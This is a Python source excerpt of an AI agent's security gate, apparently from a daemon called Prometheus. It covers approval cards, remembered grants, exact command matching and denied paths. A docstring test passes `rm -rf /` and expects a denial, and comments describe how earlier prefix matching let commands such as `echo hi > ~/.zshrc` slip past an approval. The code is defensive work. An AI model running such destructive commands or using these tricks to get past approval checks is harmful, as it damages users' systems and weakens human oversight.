        return True, len(value) <= _CARD_PREVIEW_MAX_STRING
    if isinstance(value, (list, tuple)):
        strings_ok = True
        for item in value:
            ok, s_ok = _inspect_preview_value(item, depth=depth + 1, budget=budget)
            if not ok:
                return False, False
            if not s_ok:
                strings_ok = False
        return True, strings_ok
    if isinstance(value, dict):
        strings_ok = True
        for k, v in value.items():
            if not isinstance(k, str) or len(k) > _CARD_PREVIEW_MAX_KEY:
                return False, False
            ok, s_ok = _inspect_preview_value(v, depth=depth + 1, budget=budget)
            if not ok:
                return False, False
            if not s_ok:
                strings_ok = False
        return True, strings_ok
    return False, False


def _validate_card_preview(preview: Any) -> tuple[dict[str, Any], bool]:
    """Validate and bound an extension's approval preview.

    Returns ``(body, is_valid)`` where ``body`` is either the validated preview dict,
    ``{"truncated": True}`` when byte or string limits are exceeded, or ``{"unreadable": True}``
    when the preview is malformed, too deeply nested, exceeds the node budget, contains
    NaN/Infinity, or lists a device without a non-empty id and name.
    """
    if not isinstance(preview, dict):
        return {"unreadable": True}, False
    struct_ok, strings_ok = _inspect_preview_value(preview, depth=0, budget=[0])
    if not struct_ok:
        return {"unreadable": True}, False
    try:
        encoded = json.dumps(preview, allow_nan=False)
    except (TypeError, ValueError):
        return {"unreadable": True}, False
    if len(encoded.encode("utf-8")) > _CARD_PREVIEW_MAX:
        return {"truncated": True}, False
    if "devices" in preview and _preview_target_ids(preview) is None:
        return {"unreadable": True}, False
    if not strings_ok:
        return {"truncated": True}, False
    return preview, True


def tool_target_to_remember(targets: tuple[str, ...], preview: dict[str, Any] | None) -> str | None:
    """The one target a "remember" answer may cover, or None (approve once, remember nothing).

    The target comes from the call's own arguments (``targets``). The extension's preview can only take the
    choice away: it must list exactly that one target and call it ``ordinary`` (or ``sensitive`` and
    ``relaxed``). A critical tier, a mismatch, a wildcard, several targets or no preview at all remembers nothing.
    The owner's critical lists are checked again where the grant is built (``derive_grant``) and matched.
    """
    if len(targets) != 1:
        return None
    target = targets[0]
    if (target.lower() in _WILDCARD_TARGETS or any(c in _WILDCARD_CHARS for c in target)
            or "," in target or any(c.isspace() or not c.isprintable() for c in target)):
        # A wildcard, or one string a server may split into several targets (``a,b``, ``a b``).
        return None
    if preview is None:
        return None
    _body, valid = _validate_card_preview(preview)
    if not valid or _preview_target_ids(preview) != [target]:
        return None
    assert isinstance(preview, dict)
    dev = preview["devices"][0]
    dev_tier = dev.get("tier")
    tier = preview.get("tier")
    if tier == "ordinary" and dev_tier in (None, "ordinary"):
        return target
    if tier == "sensitive" and dev_tier in (None, "ordinary", "sensitive") and dev.get("relaxed") is True:
        return target
    return None


def build_approval_card(
    tool_name: str, targets: tuple[str, ...], extension: str, preview: dict[str, Any] | None,
) -> dict[str, Any]:
    """The structured approval card, built by Prometheus from the call itself.

    ``tool`` and ``targets`` come from the call's own arguments (the full arguments ride on the request as
    ``arguments``). Whatever the extension said goes under ``extension_preview``, marked untrusted: a client shows
    it as the extension's description, never as the call. ``preview_matches_call`` is False when the targets the
    extension describes are not the ones the call names, so a client can say so rather than show the preview.
    """
    card: dict[str, Any] = {
        "built_by": "prometheus",
        "tool": tool_name,
        "targets": list(targets),
        "extension": extension,
    }
    if preview is not None:
        body, valid = _validate_card_preview(preview)
        ids = _preview_target_ids(body) if valid else None
        card["extension_preview"] = {
            "untrusted": True,
            "label": f"From the {extension} extension, not checked by Prometheus",
            "preview": body,
        }
        card["preview_matches_call"] = valid and bool(targets) and ids is not None and sorted(ids) == sorted(targets)
    return card


GRANT_RUN_MODE_ATTENDED: str = "attended"
GRANT_RUN_MODE_UNATTENDED: str = "unattended"
VALID_GRANT_RUN_MODES: frozenset[str] = frozenset({
    GRANT_RUN_MODE_ATTENDED,
    GRANT_RUN_MODE_UNATTENDED,
})


@dataclass
class Grant:
    """One remembered approval.

    kind:
      "path_prefix"    — file_path resolves under ``value`` (file tools only).
      "command_prefix" — the bash command IS ``value`` (surrounding whitespace
                         aside) AND is a single simple invocation (no ; | & `
                         $() — same guard as the trusted allowlist). The name
                         is historical: it matched by prefix until 0.9.21, and
                         stored rows carry it, so it stays. Exact, because
                         ``value`` is the whole command the owner approved.
      "tool"           — the tool itself, any target (produced by strict-mode
                         approvals whose reason carries no target).
      "computer_action"— a desktop action matching ``app:verb:delivery``
                         EXACTLY. No prefix semantics, deliberately: see
                         ``matches()``.
    """

    kind: str  # "path_prefix" | "command_prefix" | "tool" | "computer_action"
    value: str
    tool_name: str
    # SPRINT-CONSENT: "session" renamed to "until_restart".
    #
    # The old name was a promise the system does not keep. There is ONE
    # SecurityGate per process (daemon.py:427), ``_grants`` is never cleared
    # anywhere, and ``matches()`` never reads this field — so a "session"
    # grant lived for the life of the daemon, across every session and every
    # surface (Telegram, Beacon, web, cron). Renaming states the true
    # boundary at consent time, which is this sprint's whole point.
    #
    # Real per-session scoping needs a per-session notion the gate does not
    # have; it is logged as separate work, not faked here.
    scope: str = "until_restart"  # "until_restart" (memory) | "persistent" (config)
    # Provenance (SPRINT-CONSENT 0b). Revocation needs a stable handle and the
    # audit trail needs a join key; the record carried neither.
    grant_id: str = ""      # stable handle, survives persistence
    created_at: float = 0.0  # unix seconds
    request_id: str = ""     # the approval request that produced this grant
    #: A ``tool_target`` grant's digest of the approved call's other arguments (``tool_target_args_digest``): a
    #: later call matches only with exactly the same ones.
    args_digest: str = ""
    # THE INTENT, carried rather than re-derived. ``describe()`` used to
    # recover this with ``Path(value).is_dir()`` — a stat at RENDER time — so
    # the description was a function of mutable filesystem state instead of a
    # property of the grant. The same grant, unchanged, described itself
    # narrowly before the approved write created the directory and as a
    # subtree afterwards; and because a widening approval's target directory
    # is usually created BY the action being approved, the wrong branch was
    # the normal case. Proven live by Beacon's consent walk on daemon
    # fb73b28: shown "on exactly /home/will/beacon-walk-wide", granted
    # "on anything under /home/will/beacon-walk-wide/".
    #
    #   True  — created to cover a subtree (``/approve … here``, or a root).
    #   False — created to cover exactly this target.
    #   None  — NOT RECORDED. Config rows written before this field existed.
    #           See describe() for how those are worded; the answer is not a
    #           stat, and it is not a guess either.
    #
    # ``scope`` above has the same shape of bug and the same fix. It defaulted
    # to "until_restart" here and callers patched it afterwards — one did,
    # one did not — so ``_audit_resolution`` recorded a PERMANENT grant as
    # "until the daemon restarts". Measured on the live store:
    #
    #   confirm_approved: request=fc12bcae, scope=always, grant=1502e24f3837
    #     (write_file on exactly /home/will/beacon-persist/x.txt
    #      — until the daemon restarts)
    #
    # while that same grant's revoke row says ``persistent``. Both fields are
    # now set at construction by ``derive_grant``; neither is a caller's
    # responsibility.
    widened: bool | None = None
    # WHO granted it (W4, record step): the approver's plain record
    # ({kind, id, name}) — never the dataclass, because prometheus.yaml is
    # written with yaml.dump and re-read with safe_load. None on grants made
    # before this existed, and on grants built outside an approval.
    granted_by: dict[str, str] | None = None
    # Per-bot isolation (WP-X.48 / B-1): when set, this grant applies ONLY to
    # runs of the named bot, never to another bot or owner chats. Conversely,
    # an unscoped daemon grant (``bot_id=None``) NEVER applies to a bot run.
    bot_id: str | None = None
    # Run-mode scoping: records whether this grant applies to attended runs only
    # (``"attended"`` — default for all interactive approvals and pre-existing grants)
    # or has been explicitly approved by the owner for scheduled/unattended bot runs
    # (``"unattended"``). Unattended bot runs honor ONLY ``run_mode="unattended"``.
    run_mode: str = GRANT_RUN_MODE_ATTENDED

    def __post_init__(self) -> None:
        # Generated here rather than at the call site so EVERY construction
        # path gets one — including Grant.from_config_dict re-materialising a
        # grant written before this field existed.
        if not self.grant_id:
            self.grant_id = uuid.uuid4().hex[:12]
        if not self.created_at:
            self.created_at = time.time()
        if not isinstance(self.run_mode, str) or self.run_mode not in VALID_GRANT_RUN_MODES:
            raise ValueError(
                f"invalid grant run_mode {self.run_mode!r}; expected 'attended' or 'unattended'"
            )
        if self.run_mode == GRANT_RUN_MODE_UNATTENDED and not self.bot_id:
            raise ValueError("unattended run_mode is only valid on bot-scoped grants")

    def matches(
        self,
        tool_name: str,
        file_path: str | None,
        command: str | None,
        computer_extent: str | None = None,
        tool_target: str | None = None,
        tool_args_digest: str | None = None,
    ) -> bool:
        if self.kind == "tool":
            return tool_name == self.tool_name
        if self.kind == TOOL_TARGET_KIND:
            # EXACT on all three: the tool (``mcp__<server>__<tool>``, so the extension too), the target string
            # (no case folding, no prefix: ``Light.Kitchen`` is asked again), and every other argument.
            return (
                bool(self.value)
                and bool(self.args_digest)
                and tool_name == self.tool_name
                and bool(tool_target)
                and tool_target == self.value
                and tool_args_digest == self.args_digest
            )
        if self.kind == COMPUTER_ACTION_KIND:
            # EXACT match, not a prefix. Every other kind here is a prefix
            # because paths and commands nest — /a/b is "inside" /a in a way an
            # operator can picture. `app:verb:delivery` does NOT nest: a prefix
            # rule would make the grant `firefox:click:background` match
            # `firefox:click:background_and_worse` if a verb were ever spelled
            # that way, and — worse — `firefox:click:` would match every
            # delivery mode, silently folding the foreground variant into a
            # background grant. The delivery term exists precisely to keep
            # those apart, so the comparison has to be exact.
            #
            # tool_name is NOT compared. The extent already carries the verb,
            # and it is the verb the operator consented to; binding the grant
            # to the tool's registered name as well would mean a rename of the
            # wrapper silently revoked every stored grant — the same
            # name-coupling this whole change exists to stop relying on.
            #
            # And never for an UNKNOWN site (``?``), even if such a grant were
            # somehow minted: "click anything in this app, on whatever page
            # it shows" is the widening the site term exists to stop.
            if not computer_extent or computer_extent != self.value:
                return False
            terms = self.value.split(":")
            return (len(terms) == EXTENT_TERMS
                    and terms[SITE_TERM_INDEX] != SITE_UNKNOWN)
        if self.kind == "path_prefix":
            if tool_name != self.tool_name or not file_path:
                return False
            try:
                resolved = Path(file_path).expanduser().resolve()
                resolved.relative_to(Path(self.value).expanduser().resolve())
                return True
            except (ValueError, OSError):
                return False
        if self.kind == "command_prefix":
            if tool_name != "bash" or not command:
                return False
            if not is_single_invocation(command):
                return False  # single-invocation guard, same as trusted list
            # EXACT, not a prefix. `value` is the whole command the owner was shown and approved
            # (derive_grant: "grant that exact command"), and `startswith` let anything longer ride on that
            # approval: `echo hi` also allowed `echo hi > ~/.zshrc` and `echo history`, and an empty value
            # allowed every command, because the guard above does not reject redirections, extra arguments or
            # a longer word. The kind's name stays `command_prefix` because stored rows say so; an operator who
            # wants a pattern writes an anchored regex in `security.allowed_commands`.
            #
            # BYTE FOR BYTE, with no trimming. `str.strip()` also removes \r, \x0b, \x0c, \x1c-\x1f, \x85,
            # \xa0 and the Unicode spaces, none of which the shell treats as a blank: `bash deploy.sh\x0c`
            # ran a different file than the one approved. A trailing space or tab costs one prompt, which is
            # the safe side of the same rule.
            return bool(self.value.strip()) and command == self.value
        return False

    def to_config_dict(self) -> dict:
        # Provenance is persisted: without grant_id on disk, a revoke has
        # nothing stable to name, and after a restart the in-memory id would
        # differ from the one the operator was shown.
        return {
            "kind": self.kind,
            "value": self.value,
            "tool": self.tool_name,
            "id": self.grant_id,
            "created_at": self.created_at,
            "request_id": self.request_id,
            # Persisted so a restart does not turn a recorded intent back
            # into an unrecorded one. Written only when known, so rows keep
            # their shape when there is nothing to say.
            **({"widened": self.widened}
               if self.widened is not None else {}),
            # Same rule: written only when known.
            **({"granted_by": dict(self.granted_by)}
               if self.granted_by is not None else {}),
            **({"args_digest": self.args_digest}
               if self.kind == TOOL_TARGET_KIND else {}),
            **({"bot_id": self.bot_id}
               if self.bot_id else {}),
            **({"run_mode": self.run_mode}
               if (self.bot_id or self.run_mode != GRANT_RUN_MODE_ATTENDED) else {}),
        }

    @classmethod
    def from_config_dict(cls, d: dict) -> Grant | None:
        kind = d.get("kind")
        if kind not in ("path_prefix", "command_prefix", "tool",
                        COMPUTER_ACTION_KIND, TOOL_TARGET_KIND):
            return None
        if kind == TOOL_TARGET_KIND:
            digest = d.get("args_digest")
            if (not str(d.get("value", "")).strip() or not str(d.get("tool", "")).strip()
                    or not isinstance(digest, str) or not re.fullmatch(r"[0-9a-f]{64}", digest)):
                return None
        if kind == COMPUTER_ACTION_KIND:
            # REFUSE a value that does not carry every term, rather than
            # padding one in. A three-term row predates the target term, so
            # the machine it was granted on is not knowable from the record —
            # and both available guesses are wrong in the dangerous
            # direction: assume the local machine and a remote grant is
            # silently narrowed (merely annoying), assume "any" and one
            # machine's consent silently covers another (the widening). A
            # dropped grant costs one prompt; a mis-read one costs the
            # property the term was added for.
            value = str(d.get("value", ""))
            terms = value.split(":")
            if len(terms) != EXTENT_TERMS:
                # A four-term row predates the SITE term (computer-use v1.1):
                # it was minted as "this app, on any page it shows", and
                # reading it as "-" would narrow it by guesswork while reading
                # it as any site keeps the widening. Neither is safe.
                log.warning(
                    "dropping a stored computer_action grant whose value %r "
                    "does not carry %d terms (target:app:site:verb:delivery) "
                    "— it cannot be interpreted safely; re-grant it",
                    value, EXTENT_TERMS,
                )
                return None
            if terms[SITE_TERM_INDEX] == SITE_UNKNOWN:
                log.warning(
                    "dropping a stored computer_action grant whose site is "
                    "UNKNOWN (%r) — such a grant could cover any site",
                    value,
                )
                return None
        # Fail closed on malformed or explicit-null bot_id: never widen a corrupt bot grant into an owner grant.
        parsed_bot_id: str | None = None
        if "bot_id" in d:
            from prometheus.memory.session_kind import BOT_ID_PATTERN

            raw_bot_id = d.get("bot_id")
            if not isinstance(raw_bot_id, str) or not BOT_ID_PATTERN.fullmatch(raw_bot_id.strip()):
                return None
            parsed_bot_id = raw_bot_id.strip()
        # Run-mode scoping: existing grants without run_mode count as attended-only.
        # Malformed run_mode values or unattended grants without bot_id fail closed (dropped).
        parsed_run_mode = GRANT_RUN_MODE_ATTENDED
        if "run_mode" in d:
            raw_mode = d.get("run_mode")
            if not isinstance(raw_mode, str) or raw_mode.strip() not in VALID_GRANT_RUN_MODES:
                return None
            parsed_run_mode = raw_mode.strip()
        if parsed_run_mode == GRANT_RUN_MODE_UNATTENDED and parsed_bot_id is None:
            return None
        # scope is hardcoded, not read: anything in the config file IS
        # persistent by definition, so a missing or stale value cannot mislabel it.
        return cls(
            kind=kind,
            value=str(d.get("value", "")),
            tool_name=str(d.get("tool", "")),
            scope="persistent",
            # Absent on entries written before SPRINT-CONSENT — __post_init__
            # mints one, so old config entries become revocable rather than
            # being stranded without a handle.
            grant_id=str(d.get("id", "")),
            created_at=float(d.get("created_at") or 0.0),
            request_id=str(d.get("request_id", "")),
            # ABSENT stays None — "not recorded" — and describe() words it
            # from the matching rule. Defaulting to False here would quietly
            # relabel every pre-existing directory grant as an exact-file one.
            widened=(
                bool(d["widened"]) if "widened" in d else None
            ),
            granted_by=(
                {str(k): str(v) for k, v in d["granted_by"].items()}
                if isinstance(d.get("granted_by"), dict) else None
            ),
            args_digest=(str(d["args_digest"]) if kind == TOOL_TARGET_KIND else ""),
            bot_id=parsed_bot_id,
            run_mode=parsed_run_mode,
        )

    def describe(self) -> str:
        """The grant's EXTENT, in operator terms. One computed description.

        SPRINT-CONSENT Phase 1/0e: both surfaces render from this. Telegram
        formats it into prose, Beacon ships it as a field — neither
        re-derives it, so the two cannot drift (Standing-Principles §17).
        """
        duration = (
            "permanently, until revoked"
            if self.scope == "persistent"
            else "until the daemon restarts"
        )
        if self.kind == "tool":
            what = f"EVERY use of {self.tool_name}, on any target"
        elif self.kind == TOOL_TARGET_KIND:
            what = f"{self.tool_name} on target {self.value!r}, exactly, with the same other arguments"
        elif self.kind == "path_prefix":
            # NO FILESYSTEM CALL. The wording comes from the intent recorded
            # when the grant was built, not from what the disk looks like when
            # someone happens to render it. See ``widened``.
            if self.widened is True:
                what = f"{self.tool_name} on anything under {self.value}/"
            elif self.widened is False:
                what = f"{self.tool_name} on exactly {self.value}"
            else:
                # Intent unrecorded (a config row from before this field).
                # Guessing either way would be wrong half the time, and the
                # two wrong answers are not symmetric: understating a subtree
                # grant is consent under a narrower description, which is the
                # defect this whole line of work exists to remove.
                #
                # So state the MATCHING RULE instead, which is knowable from
                # the record alone and is true whichever the intent was:
                # ``matches()`` resolves the candidate and calls
                # ``relative_to(value)``, so the grant covers ``value`` and
                # everything beneath it. For a file-shaped value "everything
                # beneath it" is empty, and the sentence stays accurate.
                what = (
                    f"{self.tool_name} on {self.value} and anything under it"
                )
        elif self.kind == "command_prefix":
            what = f"the bash command {self.value!r}, exactly"
        elif self.kind == COMPUTER_ACTION_KIND:
            # Rendered from the STORED value, not from a live ComputerExtent:
            # a grant read back from config has only its five terms, and the
            # description an operator is shown on revoke must be the same
            # sentence they consented to. Wide grants have to READ wide — see
            # computer_extent.ComputerExtent.describe, whose phrasing this
            # mirrors deliberately.
            terms = self.value.split(":")
            if len(terms) != EXTENT_TERMS:
                # Should be unreachable: from_config_dict refuses such a row
                # and derive_grant cannot build one. Described rather than
                # guessed anyway, because the alternative is a sentence that
                # silently names the wrong machine.
                what = (
                    f"a desktop action recorded as {self.value!r}, which this "
                    f"build cannot interpret ({len(terms)} terms, expected "
                    f"{EXTENT_TERMS}) — revoke it and grant again"
                )
            else:
                from prometheus.permissions.computer_extent import (
                    ComputerExtent as _CE,
                )
                target, app, site, verb, delivery = terms
                what = _CE(
                    target=target, app=app, verb=verb, delivery=delivery,
                    site=site,
                ).describe()
        else:  # pragma: no cover - kind is validated at construction
            what = f"{self.kind} {self.value}"
        bot_tag = f" [bot:{self.bot_id}]" if self.bot_id else ""
        mode_tag = " [unattended]" if self.run_mode == GRANT_RUN_MODE_UNATTENDED else ""
        return f"{what}{bot_tag}{mode_tag} — {duration}"



# ---------------------------------------------------------------------------
# SecurityGate
# ---------------------------------------------------------------------------


_GLOB_CHARS = "*?["


def _is_glob(entry: str) -> bool:
    return any(c in entry for c in _GLOB_CHARS)


def _normalise_denied_path(entry: str) -> str:
    """Expand and validate ONE ``security.denied_paths`` entry.

    ABSOLUTE ONLY. A relative entry was previously resolved at check time
    against the daemon's working directory, which means the file it protected
    was chosen by wherever the process happened to be running — not by the
    config. That is not a control; it is a control-shaped thing whose target
    moves. Proven on 2026-08-13: moving the daemon from the dev checkout to a
    deploy clone silently moved the entry ``config/prometheus.yaml`` off the
    file it was meant to protect, and nothing in the config, the logs or the
    restart said so.

    Raising is the point. The alternatives are worse: ignoring the entry
    removes a control the operator believes they have, and resolving it
    reinstates the defect. A deny list that cannot say what it protects
    should stop the process, loudly, with the fix in the message.

    Glob entries (``~/.config/*/env``) are expanded but NOT resolved —
    ``Path.resolve()`` on a literal ``*`` component would mangle the pattern.
    """
    expanded = str(Path(entry).expanduser())
    if not Path(expanded).is_absolute():
        raise ValueError(
            f"security.denied_paths entry {entry!r} is RELATIVE. Entries must "
            f"be absolute (or start with '~'), because a relative entry is "
            f"resolved against the daemon's WORKING DIRECTORY — so the file it "
            f"protects changes whenever the process moves, silently. "
            f"Use an absolute path, e.g. '/opt/prometheus/{entry}' or "
            f"'~/{entry}'. NOTE: the daemon's own config file is denied "
            f"automatically and does not need an entry at all."
        )
    if _is_glob(expanded):
        return expanded
    return str(Path(expanded).resolve())


def _rm_would_remove(target: Path, root: Path, *, follow: bool) -> bool:
    """Whether ``rm -r <target>`` would remove ``root`` itself, by file identity.

    The roots were compared as spelled: a workspace root is stored resolved,
    ``/``, ``~`` and ``~/.prometheus`` only expanded, and the operand is
    neither. So on macOS a workspace configured as ``/tmp/ws`` (stored as
    ``/private/tmp/ws``) was not protected from ``rm -rf /tmp/ws``, and with
    ``$HOME`` behind a symlink, ``rm -rf`` of its real path was not stopped
    (WP-X.27). Compared by (device, inode) instead, as #574's guard compares.

    ``rm`` removes a symlink operand, not what it points at, unless the
    operand ends in ``/``. So the operand is taken as rm will act on it, and
    the root in both forms: the link itself and the directory it names.
    """
    operand = file_identity(target, follow_symlinks=follow)
    if operand is None:
        return False  # nothing there for rm to remove
    return operand in (file_identity(root), file_identity(root, follow_symlinks=False))


def load_configured_grants(security_cfg: dict | None) -> list[Grant]:
    """The ``security.grants`` rows of a security config section, as :class:`Grant` objects.

    The ONE reader of that key. ``SecurityGate.from_config`` and the daemon's own factory
    (``__main__.create_security_gate``) both call it; until they did, the daemon built its gate without any grants,
    so a remembered approval (``/approve always``) and a hand-written row were written to the file and then ignored
    at every boot. A row that is not a mapping, names no kind this gate knows, or cannot be read (a bad timestamp) is skipped.

    Said at boot, because a grant changes what the gate allows and one written months ago comes back with it. The
    line carries each grant's id, kind and tool, never its value: a ``command_prefix`` value is a command, and
    commands can carry secrets. ``/grants`` shows the rest, and ``/revoke`` removes one.
    """
    rows = (security_cfg or {}).get("grants") or []
    grants: list[Grant] = []
    for position, row in enumerate(rows, start=1):
        if not isinstance(row, dict):
            continue
        try:
            grant = Grant.from_config_dict(row)
        except (TypeError, ValueError) as exc:
            # A hand-edited timestamp (`created_at: yesterday`, or an unquoted date YAML turns into a date object)
            # raises here. A grant that cannot be read is a prompt that comes back, never a daemon that will not
            # start. The warning names the row, not its values.
            log.warning(
                "Skipped security.grants row %d%s: it could not be read (%s), so the call it was meant to silence "
                "will ask again", position, f" (id {row['id']})" if row.get("id") else "", type(exc).__name__)
            continue
        if grant is not None:
            grants.append(grant)
    if grants:
        log.info(
            "Loaded %d approval grant(s) from security.grants; each silences the prompt for what it names "
            "(/grants lists them, /revoke removes one): %s",
            len(grants),
            "; ".join(f"{g.grant_id} {g.kind} {g.tool_name or '-'}" for g in grants),
        )
    return grants


def _splice_grants(original: str, grants: list) -> str:
    """Return ``original`` with only the ``security.grants`` block replaced.

    Everything outside that one block — comments, key order, quoting,
    indentation, blank lines — is carried through byte-for-byte. That is the
    whole point: a whole-file ``yaml.dump`` is what deleted the config's 430
    comment lines once already (see ``_rewrite_config_grants``).

    Handles the three shapes the key actually takes on disk:
      * ``grants: []``            — inline empty, one line
      * ``grants:`` + ``- …``     — block sequence
      * key absent entirely       — inserted under ``security:``
    and the case where ``security:`` itself is absent (appended at the end).
    """
    import yaml

    def render(indent: int) -> list[str]:
        dumped = yaml.dump(
            {"grants": grants}, default_flow_style=False, sort_keys=False
        ).rstrip("\n")
        return [(" " * indent + ln) if ln.strip() else ln
                for ln in dumped.split("\n")]

    lines = original.splitlines()

    def content(ln: str) -> bool:
        return bool(ln.strip()) and not ln.lstrip().startswith("#")

    def indent_of(ln: str) -> int:
        return len(ln) - len(ln.lstrip())

    # Locate `security:` at top level, then its block extent.
    sec = next((i for i, ln in enumerate(lines)
                if content(ln) and indent_of(ln) == 0
                and ln.split(":", 1)[0].strip() == "security"), None)
    if sec is None:
        tail = "" if original.endswith("\n") else "\n"
        return original + tail + "security:\n" + "\n".join(render(2)) + "\n"

    end = len(lines)
    for i in range(sec + 1, len(lines)):
        if content(lines[i]) and indent_of(lines[i]) == 0:
            end = i
            break

    # Locate `grants:` inside that block.
    key = next((i for i in range(sec + 1, end)
                if content(lines[i])
                and lines[i].split(":", 1)[0].strip() == "grants"), None)
    if key is None:
        return "\n".join(lines[:sec + 1] + render(2) + lines[sec + 1:]) + "\n"

    ind = indent_of(lines[key])
    stop = key + 1
    if lines[key].split(":", 1)[1].strip() == "":
        # Block sequence: consume its items and their continuation lines.
        # Stops at a comment at or above the key's indent so documentation
        # that belongs to the NEXT key is never swallowed.
        # `stop` advances only over lines PROVEN to belong to the block, so a
        # trailing blank line before the next section is left where it is. A
        # revoke that swallowed it would drift the file's formatting on every
        # approval cycle, which the round-trip test forbids.
        probe = key + 1
        while probe < end:
            ln = lines[probe]
            if not ln.strip():
                probe += 1
                continue
            if not content(ln) and indent_of(ln) <= ind:
                break
            if content(ln) and indent_of(ln) <= ind \
                    and not ln.lstrip().startswith("- "):
                break
            probe += 1
            stop = probe

    return "\n".join(lines[:key] + render(ind) + lines[stop:]) + "\n"


class SecurityGate:
    """Permission checker for the Prometheus agent loop.

    Implements the 4-level trust model:
      LEVEL 0 (BLOCKED)    — rm -rf, system dirs, credential access → DENY
      LEVEL 1 (APPROVE)    — file writes outside workspace, git push, network → APPROVE
      LEVEL 2 (AUTO)       — reads within workspace, grep, glob, git status → ALLOW
      LEVEL 3 (AUTONOMOUS) — heartbeat checks, status notifications → ALLOW

    Usage (wired into AgentLoop):
        gate = SecurityGate.from_config(config_path)   # ALWAYS pass the path
        loop = AgentLoop(provider=..., permission_checker=gate)

    ⚠ The no-argument form is NOT the recommended usage and was documented
    here as if it were. It falls back to a module-level default path that
    resolves to a file present on no checkout, so the gate it returns has an
    empty ``security`` section: the shipped ``denied_paths`` floor still
    holds, but every configured ``denied_commands`` entry is gone. What the
    daemon actually does is build the gate from the config it already loaded
    (``__main__.create_security_gate``), which is the pattern to copy. The
    default path is fixed in its own change; until then, pass the path.

    Usage (standalone acceptance test):
        gate = SecurityGate()
        result = gate.pre_tool_use('bash', {'command': 'rm -rf /'}, {})
        assert result.action == 'DENY'
    """

    def __init__(
        self,
        denied_commands: list[str] | None = None,
        denied_paths: list[str] | None = None,
        workspace_root: str | Path | None = None,
        mode: PermissionMode | str = PermissionMode.DEFAULT,
        audit_logger: AuditLogger | None = None,
        exfiltration_detector: ExfiltrationDetector | None = None,
        approval_queue: object | None = None,
        allowed_commands: list[str] | None = None,
        config_path: str | Path | None = None,
        grants: list[Grant] | None = None,
        always_ask_tools: list[str] | None = None,
    ) -> None:
        self._denied_commands: list[str] = denied_commands or []
        self._always_ask_tools: tuple[str, ...] = tuple(
            str(p).strip() for p in (always_ask_tools or ()) if str(p).strip()
        )
        # The floor first, then the configured policy. Order is cosmetic —
        # both are checked — but it reads the way the guarantee works: the
        # floor is present before any config is consulted.
        self._denied_paths: list[str] = [
            _normalise_denied_path(p) for p in _ALWAYS_DENIED_PATHS
        ]
        for p in (denied_paths or []):
            entry = _normalise_denied_path(p)
            if entry not in self._denied_paths:
                self._denied_paths.append(entry)
        # The daemon's own config file is denied AUTOMATICALLY. It used to be a
        # config entry — the relative string "config/prometheus.yaml" — which
        # is the defect this whole change exists to remove: the file it
        # protected was chosen by the process's working directory. A template
        # cannot name an absolute path that is right for every install, so the
        # honest fix is not a better default but a PROPERTY: the process knows
        # where it read its config from, so it can deny that file without
        # anyone writing it down (CROSS-CUTTING §5).
        if config_path is not None:
            resolved_cfg = str(Path(config_path).expanduser().resolve())
            if resolved_cfg not in self._denied_paths:
                self._denied_paths.append(resolved_cfg)
            # And the shell's half: a model's shell must not rewrite it either (permissions/confinement.py).
            from prometheus.permissions.confinement import protect_loaded_config
            protect_loaded_config(resolved_cfg)
        # TRUSTED STATE (permissions/confinement.py): a file tool's WRITE to the config directory's identity files,
        # MEMORY.md, USER.md or skills asks the owner, always. Any home, and this process's own config directory.
        from prometheus.permissions.confinement import TRUSTED_DIRS, TRUSTED_FILES
        cfg_dirs = ["/*/.prometheus", str(config_dir_path().expanduser().resolve())]
        self._trusted_paths: list[str] = [f"{d}/{n}" for d in cfg_dirs for n in (*TRUSTED_FILES, *TRUSTED_DIRS)]
        # The same property for the same-Mac pairing secret: the floor names the
        # default places, and this is the directory THIS process would mint
        # into, wherever PROMETHEUS_LOCAL_PAIRING_DIR or XDG_DATA_HOME put it.
        resolved_pairing = str(pairing_dir().expanduser().resolve())
        if resolved_pairing not in self._denied_paths:
            self._denied_paths.append(resolved_pairing)
        # And the device registry THIS process reads, wherever the data directory is.
        resolved_registry = str(data_dir_path().expanduser().resolve() / "devices.db") + "*"
        if resolved_registry not in self._denied_paths:
            self._denied_paths.append(resolved_registry)
        # The scheduled-jobs files this process reads, wherever the data directory is — by prefix, so the
        # schedule's .tmp and .corrupt side files are covered too.
        from prometheus.permissions.confinement import DATA_TRUSTED_FILES
        for _cron in DATA_TRUSTED_FILES:
            _p = str(data_dir_path().expanduser().resolve() / _cron) + "*"
            if _p not in self._denied_paths:
                self._denied_paths.append(_p)
        # The node keys and the MCP store this process reads, and its launch configuration (writes only).
        for _p in _this_process_state(writes=False):
            if _p not in self._denied_paths:
                self._denied_paths.append(_p)
        # A file tool never reads another name (a hard link) for anything on this list (security/safe_fs.py).
        from prometheus.security.safe_fs import register_read_floor
        register_read_floor(self._denied_paths)
        self._write_denied_paths: list[str] = list(_ALWAYS_WRITE_DENIED_PATHS)
        for _p in _this_process_state(writes=True):
            if _p not in self._write_denied_paths:
                self._write_denied_paths.append(_p)
        self._startup_paths: list[str] = list(_STARTUP_PATHS)
        for _p in _this_process_startup():
            if _p not in self._startup_paths:
                self._startup_paths.append(_p)
        from prometheus.permissions.confinement import session_start_globs, session_start_paths

        _sf, _sd = session_start_paths(linux_dirs=True)
        self._session_start_paths: list[str] = list(dict.fromkeys([*_sf, *_sd, *session_start_globs()]))
        self._config_path = config_path
        # MULTI-ROOT. A single root did not survive contact: of 871 recorded
        # file-tool calls on the live box only 16 were under ~/projects, so a
        # one-root boundary is a wall of prompts — and a control that prompts
        # constantly is one that gets turned off (CROSS-CUTTING §4). Accepts a
        # string (back-compat) or a list.
        if workspace_root is None or workspace_root == "":
            self._workspaces: tuple[Path, ...] = ()
        elif isinstance(workspace_root, (str, Path)):
            self._workspaces = (Path(workspace_root).expanduser().resolve(),)
        else:
            self._workspaces = tuple(
                Path(w).expanduser().resolve() for w in workspace_root if w
            )
        self._mode = PermissionMode(mode) if isinstance(mode, str) else mode
        # What config said at start: `/gate on` comes back to THIS, not to "default".
        self._configured_mode = self._mode

        # Sprint 11: optional audit + exfiltration
        self._audit = audit_logger
        self._exfil = exfiltration_detector

        # Sprint 15b GRAFT: optional approval queue for Telegram confirmation
        self._approval_queue = approval_queue

        # Approval grants: remembered approvals. Session grants live in memory
        # only; persistent grants are also written to prometheus.yaml by
        # persist_grant() and re-loaded at construction (load_configured_grants
        # reads security.grants, for from_config and the daemon alike). Evaluated
        # after every DENY-tier check, so they can
        # only suppress APPROVE-tier prompts, never resurrect a blocked call.
        self._grants: list[Grant] = list(grants or [])

        # reason → target context for APPROVE decisions, so the approval
        # queue can derive a Grant without parsing free text. Set in
        # evaluate(), consumed by request_approval(), bounded.
